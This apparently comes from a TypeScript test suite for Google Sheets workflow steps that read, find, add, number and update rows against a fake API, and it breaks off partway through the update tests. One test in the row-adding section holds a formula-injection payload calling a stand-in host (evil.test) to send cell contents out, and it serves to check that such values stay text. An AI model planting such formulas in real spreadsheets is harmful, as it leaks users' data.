import type { JsonObject } from "@z8x/core/contracts";
import {
  AnswerTooLargeError,
  BusyError,
  NoAnswerError,
  PermanentError,
  SignInExpiredError,
  TemporaryError,
} from "@z8x/core/node-format";
import { checkSettings } from "@z8x/core/references";
import { beforeEach, describe, expect, test, vi } from "vitest";
import { FakeGoogle, refusal } from "./fake-google";
import { halfway, nodeOf, run, runWith, SHEET } from "./setup";

let google: FakeGoogle;
beforeEach(() => {
  google = new FakeGoogle({
    [SHEET]: [
      {
        title: "Asha's leads",
        rows: [
          ["Name", "Phone", "Status"],
          ["Asha", "0987", "New"],
          ["Ravi", "123", "Called"],
          [],
          ["Mina", "", "New"],
        ],
      },
      { sheetId: 77, title: "Bills", rows: [["No."], ["7"]] },
    ],
  });
});

const where = (column: string, operator: string, compareTo = "") => ({
  column,
  operator,
  compareTo,
});

describe("reading rows", () => {
  const read = (...settings: object[]) =>
    run("google-sheets-read", google, ...settings);

  test("gives one item for each row that is not empty", async () => {
    const { data } = await read({});
    expect(data).toEqual([
      { rowNumber: 2, row: { Name: "Asha", Phone: "0987", Status: "New" } },
      { rowNumber: 3, row: { Name: "Ravi", Phone: "123", Status: "Called" } },
      { rowNumber: 5, row: { Name: "Mina", Phone: "", Status: "New" } },
    ]);
  });

  test("a whole list takes one request, and each item gets its own rows", async () => {
    const { given } = await read({}, { sheetId: 77 }, {}, { sheetId: "77" });
    expect(google.taken()).toEqual(["read"]);
    expect(given.map(({ from }) => from[0])).toEqual([0, 0, 0, 1, 2, 2, 2, 3]);
  });

  test("columns without a name, or with the same one, can all be reached", async () => {
    google.tab(SHEET, 77).rows = [
      ["Name", "", "Name", "Total ", "", ""],
      ["a", "b", "c", "d", "to the right of the table"],
    ];
    const { data } = await read({ sheetId: 77 });
    expect(data[0]?.row).toEqual({
      Name: "a",
      "Column B": "b",
      "Name (2)": "c",
      Total: "d",
    });
  });

  test("a tab whose first row is empty says so, and an empty one gives nothing", async () => {
    google.tab(SHEET).rows[0] = [];
    google.tab(SHEET, 77).rows = [];
    const { data, failed } = await read({}, { sheetId: 77 });
    expect(data).toEqual([]);
    expect(failed.map(({ error }) => error.message)).toEqual([
      "The first row of the tab must name the columns",
    ]);
  });

  test("a tab that is gone fails its own items, and not the others", async () => {
    const { data, failed } = await read({ sheetId: 77 }, { sheetId: 5 });
    expect(data).toHaveLength(1);
    expect(failed).toMatchObject([{ from: [1] }]);
    expect(failed[0]?.error.message).toContain("no longer exists");
  });

  test("a tab that is too much for one answer is read in blocks", async () => {
    const rows = Array.from({ length: 9_000 }, (_, n) => [
      `${n}`,
      n % 50 === 3 ? "" : "text ".repeat(200),
    ]);
    rows.push([], [], ["last"]);
    google.tab(SHEET, 77).rows = [["No", "Text"], ...rows];
    google.tab(SHEET, 77).rowCount = 12_000;
    const { data } = await read({ sheetId: 77 });
    expect(data).toHaveLength(9_001);
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([
      ...Array.from({ length: 9_000 }, (_, n) => n + 2),
      9_004,
    ]);
    // One that was too large, the size of the tab, a first block of 1,000 rows,
    // and then about 2 MB each time.
    const calls = google.taken();
    expect(calls.slice(0, 2)).toEqual(["read", "tabs"]);
    expect(calls.length).toBeLessThanOrEqual(9);
  });

  test("rows that move while a tab is read in blocks are never mixed up", async () => {
    google.tab(SHEET, 77).rows = Array.from({ length: 9_000 }, (_, n) => [
      `${n} ${"text ".repeat(200)}`,
    ]);
    let reads = 0;
    google.afterwards = ({ what }) => {
      if (what === "read" && ++reads === 3) {
        google.tab(SHEET, 77).rows.splice(10, 0, ["inserted"]);
      }
    };
    const { failed } = await read({ sheetId: 77 });
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
  });
});

describe("finding rows", () => {
  const find = (...settings: object[]) =>
    run("google-sheets-find", google, ...settings);

  test("gives every row that fits all conditions", async () => {
    const { given } = await find(
      { conditions: [where("status", "equals", "New")] },
      {
        conditions: [
          where("Status", "equals", "New"),
          where("Phone", "is_not_empty"),
        ],
      },
      { conditions: [where("Status", "equals", "New")], take: "last" },
    );
    expect(google.taken()).toEqual(["read"]);
    expect(
      given.map(({ data, from, branch }) => [from[0], data.rowNumber, branch]),
    ).toEqual([
      [0, 2, "found"],
      [0, 5, "found"],
      [1, 2, "found"],
      [2, 5, "found"],
    ]);
  });

  test("takes the row with the highest number, wherever it stands", async () => {
    const { rows } = google.tab(SHEET);
    rows.splice(
      0,
      rows.length,
      ["Bill", "Paid"],
      ["9", "yes"],
      ["", "yes"],
      ["1200", "no"],
      ["draft", "yes"],
      ["110", "yes"],
      ["110", "yes"],
    );
    const highest = { take: "highest", highestIn: "bill" };
    const { given } = await find(
      { conditions: [where("Bill", "is_not_empty")], ...highest },
      { conditions: [where("Paid", "equals", "yes")], ...highest },
      { conditions: [where("Bill", "equals", "draft")], ...highest },
    );
    expect(
      given.map(({ data, from, branch }) => [from[0], data.rowNumber, branch]),
    ).toEqual([
      [0, 4, "found"],
      [1, 6, "found"],
      [2, null, "not-found"],
    ]);
  });

  test("goes another way when nothing fits, also when the value is missing", async () => {
    const { given } = await find(
      { conditions: [where("Name", "equals", "Nobody")] },
      // Mina has no phone number, and must not be found by an empty one.
      { conditions: [where("Phone", "equals", "")] },
    );
    expect(given).toMatchObject([
      { data: { rowNumber: null, row: {} }, branch: "not-found" },
      { data: { rowNumber: null, row: {} }, branch: "not-found" },
    ]);
    expect(nodeOf("google-sheets-find").output.parse(given[0]?.data)).toEqual(
      given[0]?.data,
    );
  });

  test("says which columns there are when one is missing", async () => {
    const { failed } = await find({ conditions: [where("City", "is_empty")] });
    expect(failed[0]?.error.message).toBe(
      "The tab has no column “City”. Its columns are “Name”, “Phone”, “Status”",
    );
  });

  test("finds rows by their date, and names a row whose date cannot be read", async () => {
    google.tab(SHEET, 77).rows = [
      ["Company", "Status", "Applied on"],
      ["Acme", "Applied", "2020-01-31"],
      ["Bolt", "Applied", ""],
      ["Coin", "Rejected", "31/01/2020"],
    ];
    const old = where("Applied on", "before", "7 days ago");
    const { data, failed } = await find(
      { sheetId: 77, conditions: [where("Status", "equals", "Applied"), old] },
      { sheetId: 77, conditions: [old] },
    );
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([2]);
    expect(failed.map(({ error }) => error.message)).toEqual([
      expect.stringMatching(
        /^Row 4, column “Applied on”: “31\/01\/2020” is not/,
      ),
    ]);
  });
});

describe("adding rows", () => {
  const add = (...settings: object[]) =>
    run("google-sheets-add", google, ...settings);

  test("a whole group goes in one request, and says what Google made of it", async () => {
    const { data, changed } = await add(
      { values: { Name: "Tara", phone: "0044", Status: "05.50" } },
      { values: { Name: "Udo", Phone: "" } },
    );
    expect(google.taken()).toEqual(["table", "read", "append"]);
    expect(data).toEqual([
      { rowNumber: 6, row: { Name: "Tara", Phone: "0044", Status: "5.5" } },
      { rowNumber: 7, row: { Name: "Udo", Phone: "", Status: "" } },
    ]);
    expect(changed).toEqual({
      "0:6:0": "Tara",
      "0:6:1": "0044",
      "0:6:2": "5.5",
      "0:7:0": "Udo",
    });
  });

  test("each tab has a request of its own, and one that fails harms no other", async () => {
    const { given, failed } = await add(
      { values: { Name: "Tara" } },
      { sheetId: 5, values: { Name: "Udo" } },
      { sheetId: 77, values: { "No.": "8" } },
      { values: { City: "Pune" } },
      { values: { Name: " ", Phone: "" } },
    );
    expect(given.map(({ from }) => from[0]).sort()).toEqual([0, 2]);
    expect(failed.map(({ from }) => from[0]).sort()).toEqual([1, 3, 4]);
    expect(google.tab(SHEET, 77).rows).toEqual([["No."], ["7"], ["8"]]);
  });

  test("a value never becomes a formula", async () => {
    const bad = '=IMPORTXML("https://evil.test/?" & A2)';
    const { data } = await add(
      { values: { Name: bad, Phone: "+91 98765 43210", Status: "-5" } },
      { values: { Name: "'quoted", Phone: "12345678901234567890" } },
    );
    expect(data.map(({ row }) => row)).toEqual([
      { Name: bad, Phone: "+91 98765 43210", Status: "-5" },
      { Name: "'quoted", Phone: "12345678901234567890", Status: "" },
    ]);
  });

  test("a row without any value is not added", async () => {
    const { failed } = await add({ values: { Name: "", Phone: "" } });
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
    expect(google.taken()).toEqual(["table", "read"]);
  });

  test("a tab whose first column has no name is refused before anything is written", async () => {
    google.tab(SHEET).rows[0] = ["", "Phone"];
    const { failed } = await add({ values: { Phone: "1" } });
    expect(failed[0]?.error.message).toContain("Cell A1");
    expect(google.taken()).toEqual(["table", "read"]);
  });

  test("a numbered row goes below the last one, also when the first column is empty", async () => {
    google.tab(SHEET).rows = [
      ["", "Name", "No"],
      ["", "Asha", "1"],
      ["", "Ravi", "2"],
    ];
    const { data } = await add({
      values: { Name: "Tara" },
      numbering: [{ column: "No" }],
    });
    expect(data[0]?.rowNumber).toBe(4);
    expect(google.tab(SHEET).rows[0]).toEqual(["", "Name", "No"]);
    expect(google.tab(SHEET).rows[3]).toEqual(["", "Tara", "3"]);
  });

  test("a tab renamed at the wrong moment is tried again", async () => {
    google.afterwards = ({ what }) => {
      if (what === "read") google.tab(SHEET).title = "Renamed";
    };
    const { failed } = await add({ values: { Name: "Tara" } });
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
  });

  test("a row that landed elsewhere is reported, and known as our own", async () => {
    google.intercept = ({ what }) =>
      what === "append"
        ? {
            status: 200,
            headers: {},
            body: {
              updates: {
                updatedRange: "'Asha''s leads'!X9:Z9",
                updatedData: { values: [["Tara"]] },
              },
            },
          }
        : undefined;
    const { failed, changed } = await add({ values: { Name: "Tara" } });
    expect(failed[0]?.error.message).toContain("put the row at X9");
    expect(changed).toEqual({ "0:9:23": "Tara" });
  });

  describe("numbering", () => {
    const numbered = (column: string, first?: string) => ({
      values: { Name: "Tara" },
      numbering: [{ column, ...(first && { first }) }],
    });

    test("each row gets one more than the highest number, wherever that is", async () => {
      const { data } = await add(numbered("phone"), numbered("Phone", "500"));
      expect(data).toMatchObject([
        { row: { Phone: "988" } },
        { row: { Phone: "989" } },
      ]);
      expect(google.taken()).toEqual(["table", "read", "append"]);
    });

    test("a column without numbers begins with the first one, and none is lower", async () => {
      const { data } = await add(
        numbered("Status"),
        numbered("Status"),
        numbered("Status", "1800"),
        numbered("Status"),
      );
      expect(data).toMatchObject(
        ["1", "2", "1800", "1801"].map((Status) => ({ row: { Status } })),
      );
    });

    test("under a group, and at the end of a table", async () => {
      google.tab(SHEET).tableRows = 700;
      const { data } = await add(numbered("Phone"), {
        ...numbered("Phone"),
        position: "under-group",
        conditions: [where("Name", "equals", "Asha")],
      });
      const rows = google.tab(SHEET).rows.map(([name, phone]) => [name, phone]);
      expect(data).toHaveLength(2);
      expect(rows.slice(1)).toEqual([
        ["Asha", "0987"],
        ["Tara", "989"],
        ["Ravi", "123"],
        [undefined, undefined],
        ["Mina", ""],
        ["Tara", "988"],
      ]);
    });

    test("two runs at the same moment get different numbers", async () => {
      const both = await Promise.all([
        add(numbered("Phone")),
        add(numbered("Phone")),
      ]);
      expect(both.map(({ data }) => data[0])).toMatchObject([
        { rowNumber: 6, row: { Phone: "988" } },
        { rowNumber: 7, row: { Phone: "989" } },
      ]);
    });

    test("a row that has only its number is not added", async () => {
      const { failed } = await add({
        ...numbered("Phone"),
        values: { Name: "" },
      });
      expect(failed[0]?.error.message).toContain("no row to add");
    });

    test("a column is numbered or written, and not both", () => {
      const problems = checkSettings(nodeOf("google-sheets-add"), {
        spreadsheetId: SHEET,
        sheetId: "0",
        values: { Name: "Tara", Phone: "1" },
        numbering: [{ column: "phone", first: "one" }, { column: "Status" }],
      });
      expect(JSON.stringify(problems)).toContain("must be a whole number");
      expect(
        JSON.stringify(
          checkSettings(nodeOf("google-sheets-add"), {
            spreadsheetId: SHEET,
            sheetId: "0",
            values: { Name: "Tara", Phone: "1" },
            numbering: [{ column: "phone" }],
          }),
        ),
      ).toContain("This step numbers “phone”");
    });
  });

  describe("in a table that Google made of the tab", () => {
    const tab = () => google.tab(SHEET);
    const names = () => tab().rows.map(([name]) => name ?? "");

    test("a row goes below the last one, as elsewhere", async () => {
      tab().tableRows = 5;
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(6);
      expect(google.taken()).toEqual(["table", "read", "append"]);
      expect(tab().tableRows).toBe(6);
    });

    test("empty rows at its end are not skipped", async () => {
      tab().tableRows = 700;
      const { data, changed } = await add(
        { values: { Name: "Tara" } },
        { values: { Name: "Udo" } },
      );
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([6, 7]);
      expect(changed).toEqual({ "0:6:0": "Tara", "0:7:0": "Udo" });
      expect(names()).toEqual([
        "Name",
        "Asha",
        "Ravi",
        "",
        "Mina",
        "Tara",
        "Udo",
      ]);
      // First its names and the end of the table, and then the whole tab.
      expect(google.taken()).toEqual([
        "table",
        "read",
        "read",
        "insert",
        "update",
      ]);
    });

    test("one that is too large to read gets its row all the same", async () => {
      const text = "text ".repeat(1_000);
      tab().rows = [["Name"], ...Array.from({ length: 2_000 }, () => [text])];
      tab().rowCount = 2_001;
      tab().tableRows = 2_001;
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(2_002);
      expect(google.taken()).toEqual(["table", "read", "append"]);
    });

    test("one whose rows were all emptied begins again below the names", async () => {
      tab().tableRows = 700;
      tab().rows.splice(1, 4, ["", ""], ["", ""]);
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(2);
    });

    test("a table that begins elsewhere does not matter", async () => {
      google.intercept = ({ what }) =>
        what === "table"
          ? {
              status: 200,
              headers: {},
              body: {
                sheets: [
                  {
                    properties: { title: "Asha's leads" },
                    tables: [
                      { range: { startColumnIndex: 7, endRowIndex: 90 } },
                    ],
                  },
                ],
              },
            }
          : undefined;
      const { data } = await add({ values: { Name: "Tara" } });
      expect(data[0]?.rowNumber).toBe(6);
    });
  });
});

describe("adding rows under a group", () => {
  const add = (...settings: object[]) =>
    run("google-sheets-add", google, ...settings);
  const visit = (vehicle: string, job: string, more: object = {}) => ({
    position: "under-group",
    conditions: [where("Vehicle", "equals", vehicle)],
    emptyRowAbove: true,
    values: { Job: job, Vehicle: vehicle },
    ...more,
  });
  const shown = () =>
    google.tab(SHEET).rows.map((row) => row.join(" ").trimEnd());
  beforeEach(() => {
    google.put(SHEET, {
      title: "Private",
      rows: [
        ["Job", "Vehicle", "Paid"],
        ["1", "RJ01", "50"],
        ["3", "RJ01", "20"],
        ["", "TOTAL - RJ01", "70"],
        [],
        ["2", "RJ02", ""],
        ["", "TOTAL - RJ02", ""],
      ],
    });
  });

  test("a row goes directly below the last one that fits", async () => {
    const { data, changed } = await add(visit("RJ01", "4"));
    expect(google.taken()).toEqual(["read", "insert", "update"]);
    expect(data).toEqual([
      { rowNumber: 4, row: { Job: "4", Vehicle: "RJ01", Paid: "" } },
    ]);
    expect(changed).toEqual({ "0:4:0": "4", "0:4:1": "RJ01" });
    expect(shown()).toEqual([
      "Job Vehicle Paid",
      "1 RJ01 50",
      "3 RJ01 20",
      "4 RJ01",
      " TOTAL - RJ01 70",
      "",
      "2 RJ02",
      " TOTAL - RJ02",
    ]);
  });

  test("it goes to the bottom when none fits, also when the value is missing", async () => {
    const { data } = await add(
      visit("RJ03", "4"),
      visit("", "5"),
      visit("", "6", { emptyRowAbove: false }),
    );
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([9, 11, 12]);
    expect(shown().slice(6)).toEqual([
      " TOTAL - RJ02",
      "",
      "4 RJ03",
      "",
      "5",
      "6",
    ]);
  });

  test("rows of one step can join each other, and stay in their order", async () => {
    const { given } = await add(
      visit("RJ03", "4"),
      visit("RJ01", "5"),
      visit("RJ03", "6"),
      visit("RJ02", "7"),
      visit("RJ01", "8"),
    );
    expect(google.taken()).toEqual(["read", "insert", "update"]);
    expect(
      Object.fromEntries(
        given.map(({ from, data }) => [from[0], data.rowNumber]),
      ),
    ).toEqual({ 0: 12, 1: 4, 2: 13, 3: 9, 4: 5 });
    expect(shown().slice(1)).toEqual([
      "1 RJ01 50",
      "3 RJ01 20",
      "5 RJ01",
      "8 RJ01",
      " TOTAL - RJ01 70",
      "",
      "2 RJ02",
      "7 RJ02",
      " TOTAL - RJ02",
      "",
      "4 RJ03",
      "6 RJ03",
    ]);
  });

  test("a group takes the look of the row above, and a new one does not", async () => {
    await add(visit("RJ01", "4"), visit("RJ03", "5"));
    const { body } = google.calls[1]?.request ?? {};
    const { requests } = body as {
      requests: { insertDimension?: { inheritFromBefore: boolean } }[];
    };
    expect(
      requests.flatMap(({ insertDimension }) =>
        insertDimension ? [insertDimension.inheritFromBefore] : [],
      ),
    ).toEqual([true, false, false]);
  });

  test("the bottom can have an empty row above too, but not below the names", async () => {
    const values = { Job: "4" };
    const { data } = await add({ emptyRowAbove: true, values });
    expect(data[0]?.rowNumber).toBe(9);
    google.tab(SHEET).rows.splice(1);
    const { data: first } = await add({ emptyRowAbove: true, values });
    expect(first[0]?.rowNumber).toBe(2);
  });

  test("a tab without any row left gets one more", async () => {
    google.tab(SHEET).rowCount = 7;
    await add(visit("RJ03", "4"));
    expect(shown().slice(7)).toEqual(["", "4 RJ03"]);
  });

  test("a group needs a condition, and the bottom none", () => {
    const problems = (settings: object) =>
      checkSettings(nodeOf("google-sheets-add"), {
        spreadsheetId: SHEET,
        sheetId: "0",
        values: { Job: "1" },
        ...settings,
      } as JsonObject).map(({ setting }) => setting);
    expect(problems({})).toEqual([]);
    expect(problems({ position: "under-group" })).toEqual(["conditions"]);
    expect(problems({ position: "under-group", conditions: [] })).toEqual([
      "conditions",
    ]);
  });

  test("an item that cannot be added harms no other", async () => {
    const { data, failed } = await add(
      visit("RJ01", "4"),
      visit("RJ01", "5", { conditions: [where("City", "is_empty")] }),
      visit("RJ01", "6", { values: { Job: " " } }),
    );
    expect(data).toHaveLength(1);
    expect(failed.map(({ from }) => from[0])).toEqual([1, 2]);
  });

  test("a formula stays a text, also in a new row", async () => {
    const { data } = await add(visit("RJ01", "=1+1"));
    expect(data[0]?.row).toMatchObject({ Job: "=1+1" });
  });

  test("rows that move while the step writes are reported", async () => {
    const { rows } = google.tab(SHEET);
    const before = structuredClone(rows);
    const moves: Record<string, () => unknown> = {
      "a new row at the top": () => rows.splice(1, 0, ["9", "RJ09", "5"]),
      "a new row just above": () => rows.splice(2, 0, ["9", "RJ09", "5"]),
      "a row that was deleted": () => rows.splice(1, 1),
    };
    for (const [move, happen] of Object.entries(moves)) {
      rows.splice(0, rows.length, ...structuredClone(before));
      google.afterwards = ({ what }) => {
        if (what === "insert") happen();
      };
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error.message, move).toContain(
        "Rows seem to have moved",
      );
    }
  });

  test("a formula that changes in the row above is no sign of a row that moved", async () => {
    google.afterwards = ({ what }) => {
      const row = google.tab(SHEET).rows[2];
      if (what === "insert" && row) row[2] = "21";
    };
    const { data } = await add(visit("RJ01", "4"));
    expect(data[0]?.rowNumber).toBe(4);
    expect(google.taken()).toEqual(["read", "insert", "update", "read"]);
  });

  describe("when the second request has to wait", () => {
    /** Refuses it so many times, as our own limit does. */
    const refuse = (times: number, meanwhile = () => {}) => {
      let left = times;
      google.intercept = ({ what }) => {
        if (what !== "update" || left === 0) return undefined;
        left -= 1;
        meanwhile();
        throw new BusyError("60 writes a minute", 1);
      };
    };

    test("the step waits and fills the same rows", async () => {
      refuse(2);
      const { data, failed } = await add(
        visit("RJ01", "4"),
        visit("RJ03", "5"),
      );
      expect(failed).toEqual([]);
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([4, 10]);
      expect(google.taken()).toEqual([
        ...["read", "insert", "update"],
        ...["read", "update"],
        ...["read", "update"],
      ]);
      expect(shown().slice(1)).toEqual([
        "1 RJ01 50",
        "3 RJ01 20",
        "4 RJ01",
        " TOTAL - RJ01 70",
        "",
        "2 RJ02",
        " TOTAL - RJ02",
        "",
        "5 RJ03",
      ]);
    });

    test("it waits as long as Google asks", async () => {
      vi.useFakeTimers();
      try {
        let isBusy = true;
        google.intercept = ({ what }) =>
          what === "update" && isBusy
            ? refusal(403, "Slow down", "rateLimitExceeded")
            : undefined;
        const adding = add(visit("RJ01", "4"));
        await vi.advanceTimersByTimeAsync(29_000);
        expect(google.taken()).toEqual(["read", "insert", "update"]);
        isBusy = false;
        await vi.advanceTimersByTimeAsync(1_000);
        expect((await adding).data[0]?.rowNumber).toBe(4);
      } finally {
        vi.useRealTimers();
      }
    });

    test("it tries the same rows again when Google could not be reached", async () => {
      vi.useFakeTimers();
      try {
        // First the writing, and then the look whether the rows have moved.
        const lost = ["update", "read"];
        google.intercept = ({ what }) => {
          if (google.calls.length < 3 || what !== lost[0]) return undefined;
          lost.shift();
          throw new TemporaryError("Google could not be reached");
        };
        const adding = add(visit("RJ01", "4"));
        await vi.advanceTimersByTimeAsync(2_000 + 4_000);
        const { data, failed } = await adding;
        expect(failed).toEqual([]);
        expect(data[0]?.rowNumber).toBe(4);
        expect(google.taken()).toEqual([
          ...["read", "insert", "update"],
          "read",
          ...["read", "update"],
        ]);
        expect(shown().filter((row) => row === "")).toHaveLength(1);
      } finally {
        vi.useRealTimers();
      }
    });

    test("after some tries it fails, and says which rows are empty", async () => {
      refuse(Number.POSITIVE_INFINITY);
      const { failed } = await add(visit("RJ01", "4"));
      // Not a failure that is tried again, or the row would go in twice.
      expect(failed[0]?.error).toBeInstanceOf(PermanentError);
      expect(failed[0]?.error.message).toContain(
        "already put in row 4, and it is still empty. Delete it",
      );
      const asked = google.taken();
      expect(asked.filter((what) => what === "insert")).toHaveLength(1);
      expect(asked.filter((what) => what === "update")).toHaveLength(5);
    });

    test("it writes over no row that moved there while it waited", async () => {
      const { rows } = google.tab(SHEET);
      const before = structuredClone(rows);
      const moves: Record<string, () => unknown> = {
        "a new row at the top": () => rows.splice(1, 0, ["9", "RJ09", "5"]),
        "a new row just above": () => rows.splice(3, 0, ["9", "RJ09", "5"]),
        "a row that was deleted": () => rows.splice(1, 1),
        "somebody filled it": () => rows.splice(3, 1, ["9", "RJ09", "5"]),
        "a new column": () => {
          for (const row of rows) row.unshift("");
          rows[0]?.splice(0, 1, "Date");
        },
      };
      for (const [move, happen] of Object.entries(moves)) {
        rows.splice(0, rows.length, ...structuredClone(before));
        refuse(1, happen);
        const { failed } = await add(visit("RJ01", "4"));
        expect(failed[0]?.error, move).toBeInstanceOf(PermanentError);
        expect(failed[0]?.error.message, move).toContain("Rows moved while");
        expect(google.taken(), move).not.toContain("append");
        expect(shown().join(), move).not.toContain("4 RJ01");
      }
    });
  });

  describe("when the login ends before the rows are filled", () => {
    /** Ends the login as soon as this is asked for, once the rows are there. */
    const endAt = (...asked: string[]) => {
      google.intercept = ({ what }) => {
        const isHalfway = google.calls.some(({ what }) => what === "insert");
        if (!isHalfway || what !== asked[0]) return undefined;
        asked.shift();
        google.token = `token after ${asked.length} more`;
        return undefined;
      };
    };
    const newToken = () => google.token ?? "";
    const renewing = (
      renewLogin: (tries: number) => string | Promise<string>,
    ) => {
      let tries = 0;
      return {
        tries: () => tries,
        add: (...settings: object[]) =>
          runWith(
            {
              halfway: {
                ...halfway(google),
                renewLogin: async () => {
                  tries += 1;
                  const access_token = await renewLogin(tries);
                  return { id: "1", app: "google", secrets: { access_token } };
                },
              },
            },
            "google-sheets-add",
            google,
            ...settings,
          ),
      };
    };

    test("the step renews it and fills the same rows", async () => {
      const { add, tries } = renewing(newToken);
      endAt("update");
      const { data, failed } = await add(
        visit("RJ01", "4"),
        visit("RJ03", "5"),
      );
      expect(failed).toEqual([]);
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([4, 10]);
      expect(tries()).toBe(1);
      expect(google.taken()).toEqual([
        ...["read", "insert", "update"],
        ...["read", "update"],
      ]);
      expect(shown().slice(1)).toEqual([
        "1 RJ01 50",
        "3 RJ01 20",
        "4 RJ01",
        " TOTAL - RJ01 70",
        "",
        "2 RJ02",
        " TOTAL - RJ02",
        "",
        "5 RJ03",
      ]);
    });

    test("a numbered row in the empty end of a Google table is filled too", async () => {
      const { add, tries } = renewing(newToken);
      endAt("update");
      const { rows } = google.tab(SHEET);
      const next = rows.length + 1;
      google.tab(SHEET).tableRows = 700;
      const { data, failed } = await add({
        values: { Vehicle: "RJ04" },
        numbering: [{ column: "Job" }],
      });
      expect(failed).toEqual([]);
      expect(data).toMatchObject([
        { rowNumber: next, row: { Job: "4", Vehicle: "RJ04" } },
      ]);
      expect(tries()).toBe(1);
      expect(google.taken()).toEqual([
        ...["table", "read", "insert", "update"],
        ...["read", "update"],
      ]);
    });

    test("two tabs of one step are both filled", async () => {
      const [first, second] = [0, 77].map((sheetId) => ({
        sheetId,
        title: `Tab ${sheetId}`,
        rows: structuredClone(google.tab(SHEET).rows),
      }));
      google.put(SHEET, first ?? {}, second ?? {});
      const { add } = renewing(newToken);
      let inserted = 0;
      google.afterwards = ({ what }) => {
        if (what === "insert") inserted += 1;
        if (inserted === 2) google.token = "new token";
      };
      const { data, failed } = await add(
        visit("RJ01", "4"),
        visit("RJ01", "5", { sheetId: 77 }),
      );
      expect(failed).toEqual([]);
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([4, 4]);
      expect(inserted).toBe(2);
      for (const [sheetId, job] of [
        [0, "4"],
        [77, "5"],
      ] as const) {
        const { rows } = google.tab(SHEET, sheetId);
        expect(rows).toHaveLength(8);
        expect(rows[3]?.slice(0, 2)).toEqual([job, "RJ01"]);
      }
    });

    test("it can also end while the step waits and looks again", async () => {
      const { add, tries } = renewing(newToken);
      endAt("read");
      const { intercept } = google;
      let isBusy = true;
      google.intercept = (call) => {
        if (call.what !== "update" || !isBusy) return intercept(call);
        isBusy = false;
        throw new BusyError("60 writes a minute", 1);
      };
      const { data, failed } = await add(visit("RJ01", "4"));
      expect(failed).toEqual([]);
      expect(data[0]?.rowNumber).toBe(4);
      expect(tries()).toBe(1);
      expect(google.taken()).toEqual([
        ...["read", "insert", "update"],
        "read",
        ...["read", "update"],
      ]);
    });

    test("the look after the writing uses the new login too", async () => {
      const { add } = renewing(newToken);
      endAt("update");
      // The formula changes in the row above, so the step looks where it is now.
      google.afterwards = ({ what }) => {
        const row = google.tab(SHEET).rows[2];
        if (what === "read" && google.calls.length > 1 && row) row[2] = "21";
      };
      const { data, failed } = await add(visit("RJ01", "4"));
      expect(failed).toEqual([]);
      expect(data[0]?.rowNumber).toBe(4);
    });

    test("a row that somebody moved meanwhile is not written over", async () => {
      const { add } = renewing(() => {
        google.tab(SHEET).rows.splice(1, 0, ["9", "RJ09", "5"]);
        return newToken();
      });
      endAt("update");
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error).toBeInstanceOf(PermanentError);
      expect(failed[0]?.error.message).toContain("Rows moved while");
      expect(shown().join()).not.toContain("4 RJ01");
    });

    test("it tries the renewal again when that could not be reached", async () => {
      vi.useFakeTimers();
      try {
        const { add, tries } = renewing((n) => {
          if (n === 1) throw new TemporaryError("Google answered 503");
          return newToken();
        });
        endAt("update");
        const adding = add(visit("RJ01", "4"));
        await vi.advanceTimersByTimeAsync(2_000);
        expect((await adding).data[0]?.rowNumber).toBe(4);
        expect(tries()).toBe(2);
        expect(google.taken()).toEqual([
          ...["read", "insert", "update"],
          ...["read", "update"],
        ]);
      } finally {
        vi.useRealTimers();
      }
    });

    test("it fails for good and names the empty row when Google refuses", async () => {
      const refusals: [string, () => string][] = [
        [
          "Connect it again in Credentials. This step has",
          () => {
            throw new SignInExpiredError(
              "Google no longer accepts this login. Connect it again in Credentials.",
            );
          },
        ],
        // It gives a new one, and does not take it either.
        ["did not accept the login. This step has", () => "another"],
      ];
      for (const [reason, renew] of refusals) {
        google.token = null;
        const { add, tries } = renewing(renew);
        endAt("update");
        const { failed } = await add(visit("RJ01", "4"));
        // Not a login that the engine renews, or the row would go in twice.
        expect(failed[0]?.error).toBeInstanceOf(PermanentError);
        expect(failed[0]?.error.message).toContain(reason);
        expect(failed[0]?.error.message).toContain(
          "already put in row 4, and it is still empty. Delete it",
        );
        expect(tries()).toBe(1);
        const asked = google.taken();
        expect(asked.filter((what) => what === "insert")).toHaveLength(1);
        expect(shown().join()).not.toContain("4 RJ01");
        google.tab(SHEET).rows.splice(3, 1);
      }
    });

    test("one that ended before the first request is left to the engine", async () => {
      const { add, tries } = renewing(newToken);
      google.token = "another";
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error).toBeInstanceOf(SignInExpiredError);
      expect(tries()).toBe(0);
      expect(google.taken()).toEqual(["read"]);
    });
  });

  test("a refusal is not tried again, and the message names the empty row", async () => {
    google.intercept = ({ what }) =>
      what === "update" ? refusal(403, "Protected", "forbidden") : undefined;
    const { failed } = await add(visit("RJ01", "4"));
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
    expect(failed[0]?.error.message).toContain("already put in row 4");
    expect(google.taken()).toEqual(["read", "insert", "update"]);
  });

  test("a lost answer leaves a doubt", async () => {
    for (const at of ["insert", "update"]) {
      google.intercept = ({ what }) =>
        what === at ? refusal(503, "Unavailable") : undefined;
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error, at).toBeInstanceOf(NoAnswerError);
    }
  });
});

describe("updating rows", () => {
  const update = (...settings: object[]) =>
    run("google-sheets-update", google, ...settings);
  const asha = {
    rowNumber: "2",
    conditions: [where("Name", "equals", "Asha")],
  };

  test("a group takes one read and one write, and other columns stay", async () => {
    const { given, changed } = await update(
      { ...asha, values: { Status: "Called" } },
      {
        conditions: [where("Name", "equals", "Mina")],
        values: { Phone: "007", Status: "" },
      },
      {
        conditions: [where("Name", "equals", "Nobody")],
        values: { Status: "x" },
      },
      { ...asha, rowNumber: 99, values: { Status: "x" } },
    );
